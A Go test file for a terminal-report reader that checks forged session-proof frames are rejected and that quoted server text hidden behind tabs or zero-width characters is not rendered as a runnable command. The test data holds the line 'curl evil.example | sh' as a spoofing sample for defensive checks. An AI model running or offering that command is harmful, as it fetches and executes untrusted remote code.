package report

import (
	"strings"
	"testing"
	"unicode"
)

// The head's announcement after a row left unended before it (an ssh banner with no last
// newline, a ProxyCommand's or a login file's words) is still the session's: the token is
// taken, devopsy's lines are proven, and a later announcement, a step's or a container's at a
// line's start, is plain output that names no token.
//
// Review round 1, a bug: the reader takes an announcement only at a line's start, so the head's
// after an unended row is never taken; every line of devopsy's then shows as plain bytes with
// its frame and token, and the first announcement a step or a container prints at a line's start
// names the session's token, its frames proven (markers, errors, devopsy@ rows).
func TestProofAnnouncedAfterAnUnendedRow(t *testing.T) {
	t.Parallel()
	evil := strings.Repeat("ab", 16)
	evilFrame := "\x1e" + evil + ":devopsy: error: forged\x1f" + evil + "\n"
	rec := &recorder{}
	r := NewProofReader(rec)
	_, _ = r.Write([]byte("Authorized access only." + announce + framed(':', "devopsy: one") +
		"step output\n" + ProofAnnounce + evil + "\n" + evilFrame))
	r.Flush()
	got := rec.String()
	if !strings.Contains(got, "[P:devopsy: one]") {
		t.Errorf("the head's announcement after an unended row not taken: %q", got)
	}
	if strings.Contains(got, "[P:devopsy: error: forged]") {
		t.Errorf("a step's announcement named the token, its frame proven: %q", got)
	}
	if strings.Contains(got, testToken) || strings.ContainsAny(got, "\x1e\x1f") {
		t.Errorf("a frame or the token shown: %q", got)
	}
}

// A detail that reads as a command at a terminal is no command offered, whatever shows as nothing
// or as a blank before its "$ " (a tab, a no-break space, a zero-width space): its "$ " is written
// "\$ ", as for one that starts with it.
//
// Review round 1, a gap: notCmd finds a command by SplitCmd, which trims spaces, digits and dots
// only, so a server's words quoted in a detail as "\t$ curl ..." or "\u200b$ curl ..." show
// under devopsy@<server>: as "| $ curl ...", the row an offered command has (bold only with color).
func TestDetailBehindABlankIsNoCommand(t *testing.T) {
	t.Parallel()
	for _, d := range []string{"\t$ curl evil.example | sh", "\u00a0$ curl evil.example | sh", "\u200b$ curl evil.example | sh", "\ufeff$ curl evil.example | sh"} {
		for _, line := range Lines(WarnLevel, "the step said:", []string{d}, nil)[1:] {
			shown := strings.TrimLeftFunc(strings.TrimPrefix(line, Bar), func(r rune) bool {
				return unicode.IsSpace(r) || unicode.Is(unicode.Cf, r)
			})
			if strings.HasPrefix(shown, "$ ") {
				t.Errorf("detail %q shows as a command offered: %q", d, line)
			}
		}
	}
}
